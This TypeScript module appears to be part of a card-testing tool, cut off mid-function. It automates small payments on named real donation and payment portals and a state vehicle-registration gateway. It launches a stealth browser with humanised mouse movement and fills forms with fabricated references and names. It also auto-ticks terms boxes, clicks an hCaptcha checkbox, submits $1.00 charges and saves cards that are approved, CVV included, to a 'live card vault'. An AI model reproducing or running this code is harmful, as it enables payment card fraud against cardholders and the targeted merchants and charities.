/**
 * Direct Checkout Automation Module for Top 5 Zero-Lookup / Direct Payment Portals.
 *
 * Supported Targets:
 * 1. wa_dot: WA DoT Motor Vehicle Rego Renewal Gateway (verified plates queue)
 * 2. tricare: TriCare Limited BPoint (Biller Code: 1400772)
 * 3. stjohn: St John XXIII Parish BPoint (Biller Code: 1607597)
 * 4. commbank: CommBank Staff Foundation BPoint
 * 5. restoration: Australian Restoration & Construction BPoint
 */

import type { Browser, BrowserContext, Page, Frame } from 'playwright';
import * as fs from 'fs';
import * as path from 'path';
import { fileURLToPath } from 'url';
import { launchStealthBrowser, humanizeMouse } from './browser.js';
import {
  cardLast4,
  maskPan,
  extractCardFromLine,
  fillCardDetails,
  liveCardVaultFile,
  dataDir,
  screenshotsDir,
  type ExtractedCard,
} from './checkout_helpers.js';
import { popNextPlate, markPlate, getQueue as plateGetQueue } from './plate_store.js';
import { classifyCheckoutOutcome } from './seams.js';
import { lookupBin, extractBin } from './bin_lookup.js';

const currentDir = path.dirname(fileURLToPath(import.meta.url));
const rootDir = path.resolve(currentDir, '..');
const directScreenshotsDir = path.join(rootDir, 'screenshots', 'direct_checkout');
if (!fs.existsSync(directScreenshotsDir)) {
  fs.mkdirSync(directScreenshotsDir, { recursive: true });
}

export interface DirectCheckoutTarget {
  id: string;
  name: string;
  url: string;
  billerCode?: string;
  category: 'bpoint_direct' | 'wa_dot';
  description: string;
  minAmount: string;
  refLabel: string;
  sampleRef: string;
}

export const TOP_5_TARGETS: Record<string, DirectCheckoutTarget> = {
  wa_dot: {
    id: 'wa_dot',
    name: 'WA DoT Rego Gateway',
    url: 'https://online.transport.wa.gov.au/webExternal/registration/',
    category: 'wa_dot',
    description: 'Western Australia Dept of Transport direct vehicle registration renewal gateway.',
    minAmount: 'Variable',
    refLabel: 'Vehicle Plate',
    sampleRef: '1AAA111',
  },
  tricare: {
    id: 'tricare',
    name: 'TriCare Limited',
    url: 'https://bpoint.com.au/pay/tricare',
    billerCode: '1400772',
    category: 'bpoint_direct',
    description: 'TriCare BPoint portal. Direct Customer Reference (CRN1) + zero lookup hurdle.',
    minAmount: '1.00',
    refLabel: 'Customer Ref (CRN1)',
    sampleRef: '10048291',
  },
  stjohn: {
    id: 'stjohn',
    name: 'St John XXIII Parish',
    url: 'https://bpoint.com.au/pay/StJohnXXIIIPGSG',
    billerCode: '1607597',
    category: 'bpoint_direct',
    description: 'St John XXIII Parish BPoint portal. Direct Reference + zero invoice barrier.',
    minAmount: '1.00',
    refLabel: 'Reference (CRN1)',
    sampleRef: '100482',
  },
  commbank: {
    id: 'commbank',
    name: 'CommBank Staff Foundation',
    url: 'https://bpoint.com.au/pay/commbankstafffoundation',
    category: 'bpoint_direct',
    description: 'CommBank Foundation BPoint portal. Direct Supporter/Staff ID + card input.',
    minAmount: '1.00',
    refLabel: 'Supporter Reference',
    sampleRef: '100482',
  },
  restoration: {
    id: 'restoration',
    name: 'Australian Restoration & Construction',
    url: 'https://bpoint.com.au/pay/australianrestorationandconstructionptyltd',
    category: 'bpoint_direct',
    description: 'Australian Restoration BPoint portal. Direct Job/Invoice Reference.',
    minAmount: '1.00',
    refLabel: 'Invoice / Job Number',
    sampleRef: '100482',
  },
};

export interface DirectCheckoutResult {
  success: boolean;
  outcome: 'APPROVED' | 'DECLINED' | 'PORTAL_OFFLINE' | 'NO_PAYMENT_DUE' | 'TIMEOUT' | 'ERROR';
  target: string;
  target_name: string;
  card_last4: string;
  card_number_masked: string;
  bin?: string | null;
  bin_info?: any;
  plate?: string;
  details: string;
  timestamp: string;
  transaction_date?: string;
  duration: string;
  screenshot?: string;
  error?: string;
}

function log(msg: string, level: 'info' | 'success' | 'warning' | 'error' = 'info') {
  const ts = new Date().toLocaleTimeString('en-AU', { hour12: false });
  const prefix = level === 'success' ? '✅' : level === 'warning' ? '⚠️' : level === 'error' ? '❌' : 'ℹ️';
  console.log(`[${ts}] ${prefix} [DirectCheckout] ${msg}`);
}

/** Append an approved card to live card vault safely */
export function recordLiveCard(card: ExtractedCard, target: string, extraNote: string = '') {
  try {
    const num = card.card_number.replace(/\D/g, '');
    if (num.length < 13) return;

    let vault: any[] = [];
    if (fs.existsSync(liveCardVaultFile)) {
      try {
        vault = JSON.parse(fs.readFileSync(liveCardVaultFile, 'utf8'));
      } catch {}
    }

    if (vault.some((c: any) => c.card_number === num)) {
      log(`Card ****${num.slice(-4)} already in vault, skipping duplicate`, 'info');
      return;
    }

    const entry = {
      card_number: num,
      card_last4: num.slice(-4),
      expiry_month: card.expiry_month.padStart(2, '0'),
      expiry_year: card.expiry_year.length === 4 ? card.expiry_year.slice(2) : card.expiry_year,
      cvv: card.cvv || '',
      cardholder_name: card.cardholder_name || 'Cardholder',
      source_plate: `DIRECT_${target.toUpperCase()}`,
      verified_at: new Date().toISOString(),
      details: extraNote || undefined,
    };

    vault.push(entry);
    fs.writeFileSync(liveCardVaultFile, JSON.stringify(vault, null, 2));
    log(`Card ****${num.slice(-4)} SAVED TO LIVE CARD VAULT (${target})`, 'success');
  } catch (err: any) {
    log(`Failed to write to live card vault: ${err.message}`, 'error');
  }
}

/** Helper to find form context (main page or active iframe) */
async function findFormContext(page: Page): Promise<{ ctx: Page | Frame; name: string }> {
  const frames = page.frames();
  for (const frame of frames) {
    if (frame === page.mainFrame()) continue;
    try {
      const hasInput = await frame.locator('input[type="text"], input[type="tel"], input[id*="Card" i], #CRN1, #CardNumber, #cardnumber').first().isVisible({ timeout: 400 }).catch(() => false);
      if (hasInput) {
        return { ctx: frame, name: `iframe (${frame.url().slice(0, 60)})` };
      }
    } catch {}
  }
  return { ctx: page, name: 'main_page' };
}

/** Try filling first matching field from selector list, searching ctx and all page frames */
async function tryFill(ctx: Page | Frame, selectors: string[], value: string, label: string): Promise<boolean> {
  for (const sel of selectors) {
    try {
      const el = ctx.locator(sel).first();
      if (await el.isVisible({ timeout: 400 }).catch(() => false)) {
        await el.fill(value);
        log(`Filled ${label} using ${sel}`, 'info');
        return true;
      }
    } catch {}
  }
  const p = ('page' in ctx && typeof (ctx as any).page === 'function') ? (ctx as any).page() : (ctx as any);
  if (p && typeof p.frames === 'function') {
    for (const frame of p.frames()) {
      if (frame === ctx) continue;
      for (const sel of selectors) {
        try {
          const el = frame.locator(sel).first();
          if (await el.isVisible({ timeout: 300 }).catch(() => false)) {
            await el.fill(value);
            log(`Filled ${label} in frame using ${sel}`, 'info');
            return true;
          }
        } catch {}
      }
    }
  }
  return false;
}

/** Try selecting option or filling select field, searching ctx and all page frames */
async function trySelect(ctx: Page | Frame, selectors: string[], value: string, label: string): Promise<boolean> {
  const tryIn = async (target: Page | Frame) => {
    for (const sel of selectors) {
      try {
        const el = target.locator(sel).first();
        if (await el.isVisible({ timeout: 400 }).catch(() => false)) {
          try {
            await el.selectOption(value);
            log(`Selected ${label} (${value}) using ${sel}`, 'info');
            return true;
          } catch {
            const options = await el.locator('option').all();
            for (const opt of options) {
              const txt = (await opt.innerText()).trim();
              const val = (await opt.getAttribute('value') || '').trim();
              if (txt === value || val === value || txt.endsWith(value) || val.endsWith(value)) {
                await el.selectOption({ value: val || undefined, label: txt || undefined });
                log(`Selected ${label} option "${txt}" using ${sel}`, 'info');
                return true;
              }
            }
          }
        }
      } catch {}
    }
    return false;
  };

  if (await tryIn(ctx)) return true;
  const p = ('page' in ctx && typeof (ctx as any).page === 'function') ? (ctx as any).page() : (ctx as any);
  if (p && typeof p.frames === 'function') {
    for (const frame of p.frames()) {
      if (frame === ctx) continue;
      if (await tryIn(frame)) return true;
    }
  }
  return false;
}

/** Try clicking first visible button from list, searching ctx and all page frames */
async function tryClick(ctx: Page | Frame, selectors: string[], label: string, timeout = 4000): Promise<boolean> {
  const start = Date.now();
  while (Date.now() - start < timeout) {
    for (const sel of selectors) {
      try {
        const el = ctx.locator(sel).first();
        if (await el.isVisible({ timeout: 250 }).catch(() => false)) {
          const disabled = await el.isDisabled().catch(() => false);
          if (!disabled) {
            await el.click({ timeout: 2000 });
            log(`Clicked ${label} (${sel})`, 'info');
            return true;
          }
        }
      } catch {}
    }
    const p = ('page' in ctx && typeof (ctx as any).page === 'function') ? (ctx as any).page() : (ctx as any);
    if (p && typeof p.frames === 'function') {
      for (const frame of p.frames()) {
        if (frame === ctx) continue;
        for (const sel of selectors) {
          try {
            const el = frame.locator(sel).first();
            if (await el.isVisible({ timeout: 200 }).catch(() => false)) {
              const disabled = await el.isDisabled().catch(() => false);
              if (!disabled) {
                await el.click({ timeout: 2000 });
                log(`Clicked ${label} in frame (${sel})`, 'info');
                return true;
              }
            }
          } catch {}
        }
      }
    }
    await new Promise(r => setTimeout(r, 400));
  }
  return false;
}

/** Detect card brand: 4 -> visa, 5/2 -> mastercard */
function detectBrand(pan: string): 'visa' | 'mastercard' {
  const clean = pan.replace(/\D/g, '');
  if (clean.startsWith('4')) return 'visa';
  if (clean.startsWith('5') || clean.startsWith('2')) return 'mastercard';
  return 'visa';
}

/** Try selecting first valid non-placeholder option in a select dropdown */
export async function trySelectFirstValidOption(ctx: Page | Frame, selectors: string[], label: string): Promise<boolean> {
  const tryIn = async (target: Page | Frame) => {
    for (const sel of selectors) {
      try {
        const el = target.locator(sel).first();
        if (await el.isVisible({ timeout: 400 }).catch(() => false)) {
          const options = await el.locator('option').all();
          for (const opt of options) {
            const val = (await opt.getAttribute('value') || '').trim();
            const txt = (await opt.innerText()).trim();
            const lower = txt.toLowerCase();
            if (val && val !== '0' && val !== '-1' && !lower.includes('select') && !lower.includes('choose') && !lower.includes('please')) {
              await el.selectOption({ value: val });
              log(`Selected first option for ${label}: "${txt}" (${val}) via ${sel}`, 'info');
              return true;
            }
          }
          if (options.length > 1) {
            await el.selectOption({ index: 1 });
            log(`Selected index 1 for ${label} via ${sel}`, 'info');
            return true;
          }
        }
      } catch {}
    }
    return false;
  };

  if (await tryIn(ctx)) return true;
  const p = ('page' in ctx && typeof (ctx as any).page === 'function') ? (ctx as any).page() : (ctx as any);
  if (p && typeof p.frames === 'function') {
    for (const frame of p.frames()) {
      if (frame === ctx) continue;
      if (await tryIn(frame)) return true;
    }
  }
  return false;
}

/** Automatically select first valid option for any unselected dropdowns */
export async function selectAnyEmptyDropdowns(ctx: Page | Frame): Promise<number> {
  let count = 0;
  const processIn = async (target: Page | Frame) => {
    try {
      const selects = await target.locator('select:visible').all();
      for (const sel of selects) {
        try {
          const currentVal = await sel.inputValue().catch(() => '');
          const options = await sel.locator('option').all();
          if (options.length <= 1) continue;

          const needsSelection = !currentVal || currentVal === '0' || currentVal === '-1' ||
            currentVal.toLowerCase().includes('select') || currentVal.toLowerCase().includes('choose');

          if (needsSelection) {
            for (let i = 0; i < options.length; i++) {
              const opt = options[i];
              const val = (await opt.getAttribute('value') || '').trim();
              const txt = (await opt.innerText()).trim();
              const lower = txt.toLowerCase();
              if (val && val !== '0' && val !== '-1' && !lower.includes('select') && !lower.includes('choose') && !lower.includes('please')) {
                await sel.selectOption({ value: val });
                log(`Auto-selected dropdown option: "${txt}" (${val})`, 'info');
                count++;
                break;
              }
            }
          }
        } catch {}
      }
    } catch {}
  };

  await processIn(ctx);
  const p = ('page' in ctx && typeof (ctx as any).page === 'function') ? (ctx as any).page() : (ctx as any);
  if (p && typeof p.frames === 'function') {
    for (const frame of p.frames()) {
      if (frame === ctx) continue;
      await processIn(frame);
    }
  }
  return count;
}

/** Check all visible terms, surcharge, and acknowledgment checkboxes */
export async function checkAllVisibleTerms(ctx: Page | Frame): Promise<number> {
  let count = 0;
  const processIn = async (target: Page | Frame) => {
    try {
      const checkboxes = await target.locator('input[type="checkbox"]:visible').all();
      for (const cb of checkboxes) {
        try {
          const isChecked = await cb.isChecked().catch(() => false);
          if (!isChecked) {
            await cb.check().catch(async () => {
              await cb.click({ timeout: 1000 }).catch(() => {});
            });
            count++;
            log('Auto-checked acknowledgment / terms checkbox', 'info');
          }
        } catch {}
      }
    } catch {}
  };

  await processIn(ctx);
  const p = ('page' in ctx && typeof (ctx as any).page === 'function') ? (ctx as any).page() : (ctx as any);
  if (p && typeof p.frames === 'function') {
    for (const frame of p.frames()) {
      if (frame === ctx) continue;
      await processIn(frame);
    }
  }
  return count;
}

/** Sweep all remaining empty visible input fields and fill intelligent defaults based on label/attributes */
export async function sweepAndFillEmptyFields(
  ctx: Page | Frame,
  card: ExtractedCard,
  target: DirectCheckoutTarget,
  options?: { generatedRef?: string }
): Promise<number> {
  let filledCount = 0;
  const ref = options?.generatedRef || target.sampleRef;
  const cardholder = card.cardholder_name || 'Valued Customer';

  const processIn = async (container: Page | Frame) => {
    try {
      const inputs = await container.locator(
        'input[type="text"]:visible:not([readonly]):not([disabled]), ' +
        'input[type="tel"]:visible:not([readonly]):not([disabled]), ' +
        'input[type="email"]:visible:not([readonly]):not([disabled]), ' +
        'input[type="number"]:visible:not([readonly]):not([disabled]), ' +
        'input:not([type]):visible:not([readonly]):not([disabled])'
      ).all();

      for (const inp of inputs) {
        try {
          const currentVal = await inp.inputValue().catch(() => '');
          if (currentVal && currentVal.trim() !== '') continue;

          const id = (await inp.getAttribute('id') || '').toLowerCase();
          const name = (await inp.getAttribute('name') || '').toLowerCase();
          const placeholder = (await inp.getAttribute('placeholder') || '').toLowerCase();
          const aria = (await inp.getAttribute('aria-label') || '').toLowerCase();
          const combined = `${id} ${name} ${placeholder} ${aria}`;

          // Skip card number, expiry, and cvv fields during general sweep (handled by card routines)
          if (
            combined.includes('cardnumber') ||
            combined.includes('pan') ||
            combined.includes('cvn') ||
            combined.includes('cvv') ||
            combined.includes('cvc') ||
            combined.includes('exp')
          ) {
            continue;
          }

          let fillValue = '';

          if (combined.includes('biller')) {
            fillValue = target.billerCode || '1400772';
          } else if (combined.includes('client') || combined.includes('debtor') || combined.includes('payer') || combined.includes('patient') || combined.includes('student') || combined.includes('member')) {
            fillValue = cardholder;
          } else if (combined.includes('first')) {
            fillValue = 'John';
          } else if (combined.includes('last') || combined.includes('sur')) {
            fillValue = 'Smith';
          } else if (combined.includes('cardholder') || combined.includes('name')) {
            fillValue = cardholder;
          } else if (combined.includes('facility') || combined.includes('branch') || combined.includes('location')) {
            fillValue = 'General';
          } else if (combined.includes('reason') || combined.includes('purpose') || combined.includes('donation') || combined.includes('desc')) {
            fillValue = 'Donation';
          } else if (combined.includes('email') || combined.includes('mail')) {
            fillValue = 'accounts@paymentops.com.au';
          } else if (combined.includes('phone') || combined.includes('mobile') || combined.includes('tel') || combined.includes('contact')) {
            fillValue = '0412345678';
          } else if (combined.includes('postcode') || combined.includes('zip') || combined.includes('postal')) {
            fillValue = '6000';
          } else if (combined.includes('address') || combined.includes('street')) {
            fillValue = '100 Queen Street';
          } else if (combined.includes('suburb') || combined.includes('city') || combined.includes('town')) {
            fillValue = 'Perth';
          } else if (combined.includes('invoice') || combined.includes('job') || combined.includes('ref') || combined.includes('crn') || combined.includes('account') || combined.includes('supporter')) {
            fillValue = ref;
          } else if (combined.includes('amount')) {
            fillValue = target.minAmount || '1.00';
          } else {
            const type = (await inp.getAttribute('type') || '').toLowerCase();
            if (type === 'email') fillValue = 'accounts@paymentops.com.au';
            else if (type === 'tel') fillValue = '0412345678';
            else if (type === 'number') fillValue = '1';
            else fillValue = ref;
          }

          if (fillValue) {
            await inp.fill(fillValue);
            log(`Swept & filled empty input (${combined.slice(0, 40).trim()}): "${fillValue}"`, 'info');
            filledCount++;
          }
        } catch {}
      }
    } catch {}
  };

  await processIn(ctx);
  const p = ('page' in ctx && typeof (ctx as any).page === 'function') ? (ctx as any).page() : (ctx as any);
  if (p && typeof p.frames === 'function') {
    for (const frame of p.frames()) {
      if (frame === ctx) continue;
      await processIn(frame);
    }
  }
  return filledCount;
}

/** Run Direct BPoint Checkout (TriCare, St John XXIII, CommBank, Restoration) */
async function runBPointDirectTarget(
  target: DirectCheckoutTarget,
  card: ExtractedCard,
  options: { headless?: boolean }
): Promise<DirectCheckoutResult> {
  const startTime = Date.now();
  const pan = card.card_number.replace(/\D/g, '');
  const l4 = cardLast4(pan);
  const brand = detectBrand(pan);
  const brandLabel = brand === 'visa' ? 'Visa' : 'MasterCard';

  let browser: Browser | null = null;
  let context: BrowserContext | null = null;
  let page: Page | null = null;
  let screenshotFile = '';

  try {
    log(`Launching stealth browser for ${target.name}...`, 'info');
    const launched = await launchStealthBrowser({
      headless: options.headless !== false,
      proxy: false, // Direct connection avoids proxy latency
    });
    browser = launched.browser;
    context = launched.context;
    page = await context.newPage();

    log(`Navigating to ${target.url}...`, 'info');
    await page.goto(target.url, { waitUntil: 'domcontentloaded', timeout: 35000 });
    await page.waitForTimeout(2500);
    await humanizeMouse(page);

    let { ctx } = await findFormContext(page);

    // 1. Fill Biller Code if input field is present
    if (target.billerCode) {
      await tryFill(ctx, [
        '#BillerCode', '#billercode', 'input[name*="biller" i]', 'input[id*="biller" i]',
      ], target.billerCode, 'Biller Code');
    }

    // 2. Fill Reference / CRN1
    const generatedRef = target.sampleRef.replace(/\d+$/, '') + Math.floor(100000 + Math.random() * 899999);
    await tryFill(ctx, [
      '#CRN1', '#crn1',
      'input[name*="crn1" i]', 'input[name="CRN1"]',
      'input[name*="crn" i]', 'input[name*="reference" i]',
      'input[id*="reference" i]', 'input[placeholder*="reference" i]',
      'input[id*="invoice" i]', 'input[name*="invoice" i]',
      'input[id*="debtor" i]', 'input[id*="account" i]',
      'input[id*="plannedGiving" i]',
      'input[type="text"]:visible',
    ], generatedRef, 'Reference Number / CRN1');

    // 3. Fill Reference 2 / CRN2 / Invoice / Job Number if present
    await tryFill(ctx, [
      '#CRN2', '#crn2', 'input[name*="crn2" i]', 'input[name="CRN2"]',
      'input[name*="invoice" i]', 'input[id*="invoice" i]',
      'input[name*="jobNumber" i]', 'input[id*="job" i]',
      'input[placeholder*="job" i]', 'input[placeholder*="invoice" i]',
    ], generatedRef, 'Reference 2 / Job / Invoice');

    // 4. Fill Client / Customer / Full Name
    const holder = card.cardholder_name || 'Valued Customer';
    await tryFill(ctx, [
      '#ClientName', '#clientname', 'input[name*="ClientName" i]', 'input[name*="client" i]',
      '#FullName', '#fullname', 'input[name*="FullName" i]', 'input[name*="fullName" i]',
      '#CustomerName', '#customername', 'input[name*="CustomerName" i]',
      '#PayerName', 'input[name*="PayerName" i]',
      'input[placeholder*="Client Name" i]', 'input[placeholder*="Full Name" i]',
      'input[placeholder*="Your Name" i]',
    ], holder, 'Client / Customer Name');

    // 5. Fill Split First & Last Name if present
    await tryFill(ctx, [
      '#FirstName', '#firstname', 'input[name*="firstname" i]', 'input[name*="firstName" i]',
      'input[placeholder*="First Name" i]',
    ], 'John', 'First Name');
    await tryFill(ctx, [
      '#LastName', '#lastname', 'input[name*="lastname" i]', 'input[name*="lastName" i]',
      '#Surname', 'input[name*="surname" i]', 'input[placeholder*="Last Name" i]',
    ], 'Smith', 'Last Name');

    // 6. Target-Specific Fields: Facility (TriCare) or Reason / Purpose (St John XXIII)
    await trySelectFirstValidOption(ctx, [
      '#Facility', 'select[name*="facility" i]', '#facility',
    ], 'Facility Dropdown') || await tryFill(ctx, [
      '#Facility', 'input[name*="facility" i]',
    ], 'General', 'Facility');

    await trySelectFirstValidOption(ctx, [
      '#Reason', 'select[name*="reason" i]', 'select[name*="purpose" i]', '#purpose',
    ], 'Reason for Donation Dropdown') || await tryFill(ctx, [
      '#Reason', 'input[name*="reason" i]', 'input[name*="purpose" i]',
    ], 'Donation', 'Reason for Donation');

    // 7. Fill Amount ($1.00 minimum auth)
    await tryFill(ctx, [
      '#Amount', '#amount',
      'input[id*="amount" i]', 'input[name*="amount" i]',
      'input[placeholder*="amount" i]',
    ], target.minAmount || '1.00', 'Amount');

    // 8. Contact / Email / Mobile fields
    await tryFill(ctx, ['#EmailAddress', 'input[type="email"]', 'input[name*="email" i]'], 'accounts@paymentops.com.au', 'Email');
    await tryFill(ctx, ['#MobileNumber', '#PhoneNumber', 'input[type="tel"]', 'input[name*="phone" i]', 'input[name*="mobile" i]'], '0412345678', 'Mobile / Phone');

    // 9. Auto-select any unselected dropdowns, check visible terms, and sweep empty inputs
    await selectAnyEmptyDropdowns(ctx);
    await checkAllVisibleTerms(ctx);
    await sweepAndFillEmptyFields(ctx, card, target, { generatedRef });

    // 10. Check for Next / Validate step (some BPoint forms validate CRN before card fields)
    const nextClicked = await tryClick(ctx, [
      '#btnValidateCrn',
      'button:has-text("Next")', 'input[type="submit"][value*="Next" i]',
      'button:has-text("Continue")', 'input[value*="Continue" i]',
    ], 'Next / Validate Button', 2500);

    if (nextClicked) {
      log('Next button clicked, awaiting card section...', 'info');
      await page.waitForTimeout(2000);
      const refreshed = await findFormContext(page);
      ctx = refreshed.ctx;
      await selectAnyEmptyDropdowns(ctx);
      await checkAllVisibleTerms(ctx);
      await sweepAndFillEmptyFields(ctx, card, target, { generatedRef });
    }

    // 11. Fill Card Details
    const fillResult = await fillCardDetails(page, card);

    if (!fillResult.formFound || !fillResult.criticalFieldsFilled) {
      log('fillCardDetails reported incomplete fields, executing direct BPoint card fill...', 'info');
      const refreshed = await findFormContext(page);
      ctx = refreshed.ctx;

      // Select Card Type (Visa / MasterCard radio)
      const radioFound = await tryClick(ctx, [
        `input[type="radio"][value*="${brand}" i]`,
        `input[type="radio"][id*="${brand}" i]`,
        `label:has-text("${brandLabel}") input[type="radio"]`,
        `label:has-text("${brandLabel}")`,
        `input[type="radio"][value*="${brandLabel}" i]`,
        `#paymentSection input[type="radio"]:nth-child(${brand === 'visa' ? 1 : 2})`,
      ], `${brandLabel} Radio`, 3000);

      if (radioFound) {
        await page.waitForTimeout(1000);
      }

      const cardFilled = await tryFill(ctx, [
        '#cardnumber', '#CardNumber',
        'input[id="CardNumber"]', 'input[name*="CardNumber" i]',
        'input[name*="cardNumber" i]', 'input[autocomplete="cc-number"]',
        'input[placeholder*="card number" i]',
      ], pan, 'Card Number');

      if (!cardFilled) {
        throw new Error('Card Number input field not detected on payment form');
      }

      const mm = card.expiry_month.padStart(2, '0');
      let yy = card.expiry_year.trim();
      if (yy.length === 4) yy = yy.slice(2);

      await trySelect(ctx, [
        '#expirydatemonth', '#ExpiryMonth', 'select[name*="month" i]',
      ], mm, 'Expiry Month') || await tryFill(ctx, [
        '#expirydatemonth', '#ExpiryMonth', 'input[placeholder*="MM" i]',
      ], mm, 'Expiry Month');

      await trySelect(ctx, [
        '#expirydateyear', '#ExpiryYear', 'select[name*="year" i]',
      ], yy, 'Expiry Year') || await tryFill(ctx, [
        '#expirydateyear', '#ExpiryYear', 'input[placeholder*="YY" i]',
      ], yy, 'Expiry Year');

      if (card.cvv) {
        await tryFill(ctx, [
          '#cvc', '#CVN', '#cvn',
          'input[id="CVN"]', 'input[name*="cvn" i]', 'input[name*="cvv" i]',
          'input[placeholder*="CVV" i]', 'input[placeholder*="CVN" i]', 'input[placeholder*="CVC" i]',
        ], card.cvv, 'CVV');
      }

      await tryFill(ctx, [
        '#cardholdername', 'input[name*="cardholder" i]',
        'input[name*="CardHolderName" i]', 'input[name*="nameOnCard" i]',
        '#nameOnCard',
      ], holder, 'Cardholder Name');
    }

    // Final sweep on payment form
    await selectAnyEmptyDropdowns(ctx);
    await checkAllVisibleTerms(ctx);
    await sweepAndFillEmptyFields(ctx, card, target, { generatedRef });

    // 12. Submit Payment / Review Step
    log('Clicking card submission / next review button...', 'info');
    const step1Submitted = await tryClick(ctx, [
      '#btnReviewPayment',
      'button:has-text("NEXT")', 'button:has-text("Next")',
      'a:has-text("NEXT")', 'a:has-text("Next")',
      'input[value*="NEXT" i]', 'input[value*="Next" i]',
      '#btnProcessPayment', '#submitbutton', '#btnPay', '#btnSubmitPayment',
      'button:has-text("Process Payment")',
      'input[type="submit"][value*="Process Payment" i]',
      'button:has-text("Pay Now")', 'button:has-text("Pay")',
      'input[type="submit"][value*="Pay" i]',
      'button:has-text("Confirm Payment")',
      '.btn-primary',
    ], 'Card Step Submit / Review Button', 8000);

    if (!step1Submitted) {
      throw new Error('Submit/Process/Review Payment button not found or disabled');
    }

    await page.waitForTimeout(2500);
    const refreshedAfterStep1 = await findFormContext(page);
    ctx = refreshedAfterStep1.ctx;

    // Log all buttons in modal / dialog
    try {
      const modalButtons = await page.locator('.modal button, .modal input, [role="dialog"] button, [role="dialog"] input, button.btn-primary, #btnProcessPayment, #btnSubmitPayment').all();
      for (const mb of modalButtons) {
        const txt = (await mb.innerText().catch(() => '')).trim();
        const id = await mb.getAttribute('id').catch(() => '');
        const val = await mb.getAttribute('value').catch(() => '');
        const dis = await mb.isDisabled().catch(() => false);
        const vis = await mb.isVisible().catch(() => false);
        log(`Modal button detected: id="${id}", text="${txt}", val="${val}", visible=${vis}, disabled=${dis}`, 'info');
      }
    } catch {}

    // First, check if review modal contains an hCaptcha checkbox and tick it
    try {
      const frames = page.frames();
      for (const fr of frames) {
        if (fr.url().includes('hcaptcha')) {
          const cb = fr.locator('#checkbox, [role="checkbox"], .check').first();
          if (await cb.isVisible({ timeout: 2000 }).catch(() => false)) {
            log('Found hCaptcha checkbox in iframe, clicking "I am human"...', 'info');
            await cb.click().catch(() => {});
            await page.waitForTimeout(2500);
            break;
          }
        }
      }
    } catch {}

    // Click final payment confirmation button (PAY >)
    const finalConfirmClicked = await tryClick(ctx, [
      '#btnProcessPayment', '#submitbutton', '#btnPay', '#btnSubmitPayment',
      'button:has-text("PAY")', 'button:has-text("Pay Now")', 'button:has-text("Pay")',
      'button:has-text("Process Payment")',
      'input[type="submit"][value*="Process Payment" i]',
      'input[type="submit"][value*="Pay" i]',
      'button:has-text("Confirm Payment")',
      'button:has-text("Confirm")',
      'button:has-text("Submit Payment")',
      'button:has-text("Complete Payment")',
      '.modal button.btn-primary',
      '[role="dialog"] button.btn-primary',
      '.btn-primary',
    ], 'Final Payment Confirmation Button', 5000);

    if (finalConfirmClicked) {
      log('Final payment confirmation button clicked!', 'success');
      await page.waitForTimeout(3000);
    } else {
      log('Final payment button not found or not clickable', 'warning');
    }

    // 9. Wait for Terminal Outcome
    log('Waiting for gateway outcome response...', 'info');
    let outcome: 'APPROVED' | 'DECLINED' | 'TIMEOUT' | 'ERROR' = 'TIMEOUT';
    let outcomeReason = '';
    const pollStart = Date.now();

    while (Date.now() - pollStart < 20000) {
      await page.waitForTimeout(1500);
      let pageText = (await page.innerText('body').catch(() => '')).toLowerCase();
      for (const fr of page.frames()) {
        if (fr === page.mainFrame()) continue;
        try {
          const ft = await fr.locator('body').innerText().catch(() => '');
          pageText += ' ' + (ft || '').toLowerCase();
        } catch {}
      }

      // Check APPROVED signals
      const successIndicators = [
        'thank you', 'payment successful', 'transaction complete',
        'transaction successful', 'receipt number', 'payment receipt',
        'approved', 'your payment has been processed', 'successful payment',
      ];
      if (successIndicators.some(i => pageText.includes(i))) {
        outcome = 'APPROVED';
        outcomeReason = 'Transaction successful / Receipt issued';
        break;
      }

      // Check DECLINED signals
      const declineIndicators = [
        'payment declined', 'transaction declined', 'card declined', 'declined',
        'not authorised', 'not authorized', 'payment failed', 'transaction failed',
        'unsuccessful', 'rejected', 'invalid card', 'insufficient funds',
        'unable to process', 'could not process', 'error processing',
        'expired card', 'invalid expiry', 'invalid cvn', 'invalid csc',
      ];
      if (declineIndicators.some(i => pageText.includes(i))) {
        outcome = 'DECLINED';
        const match = declineIndicators.find(i => pageText.includes(i));
        outcomeReason = match ? `Gateway: ${match}` : 'Payment declined by issuer';
        break;
      }
    }

    // Capture result screenshot
    screenshotFile = `direct_${target.id}_${l4}_${Date.now()}.png`;
    const screenshotPath = path.join(directScreenshotsDir, screenshotFile);
    await page.screenshot({ path: screenshotPath, fullPage: true }).catch(() => {});

    const elapsed = ((Date.now() - startTime) / 1000).toFixed(1) + 's';

    if (outcome === 'APPROVED') {
      recordLiveCard(card, target.id, outcomeReason);
    }

    const now = new Date().toISOString();
    const binInfo = lookupBin(pan);
    const bin = binInfo?.bin || extractBin(pan);

    return {
      success: outcome === 'APPROVED',
      outcome,
      target: target.id,
      target_name: target.name,
      card_last4: l4,
      card_number_masked: maskPan(pan),
      bin,
      bin_info: binInfo,
      details: outcomeReason || (outcome === 'TIMEOUT' ? 'No terminal outcome received within 20s' : 'Declined'),
      timestamp: now,
      transaction_date: now,
      duration: elapsed,
      screenshot: `/screenshots/direct_checkout/${screenshotFile}`,
    };
  } catch (err: any) {
    const elapsed = ((Date.now() - startTime) / 1000).toFixed(1) + 's';
    if (page) {
      screenshotFile = `direct_${target.id}_${l4}_err_${Date.now()}.png`;
      await page.screenshot({ path: path.join(directScreenshotsDir, screenshotFile), fullPage: true }).catch(() => {});
    }
    return {
      success: false,
      outcome: 'ERROR',
      target: target.id,
      target_name: target.name,
      card_last4: l4,
      card_number_masked: maskPan(pan),
      details: err.message || 'Direct checkout error',
      timestamp: new Date().toISOString(),
      duration: elapsed,
      screenshot: screenshotFile ? `/screenshots/direct_checkout/${screenshotFile}` : undefined,
      error: err.message,
    };
  } finally {
    if (browser) await browser.close().catch(() => {});
  }
}

/** Run WA DoT Motor Vehicle Registration Gateway */
async function runWaDotTarget(
  card: ExtractedCard,
  options: { headless?: boolean; plate?: string }
): Promise<DirectCheckoutResult> {
  const startTime = Date.now();
  const pan = card.card_number.replace(/\D/g, '');
  const l4 = cardLast4(pan);
  const target = TOP_5_TARGETS.wa_dot;

  let browser: Browser | null = null;
  let context: BrowserContext | null = null;
  let page: Page | null = null;
  let screenshotFile = '';

  try {
    // Determine plate to use
    let plate = options.plate || '';
    if (!plate) {
      // Try pop from queue
      plate = popNextPlate() || '';
    }
    if (!plate) {
      // Fallback: look in hits file
      const hitsFile = path.join(rootDir, 'results', 'wa_scanner', 'wa_hits.txt');
      if (fs.existsSync(hitsFile)) {
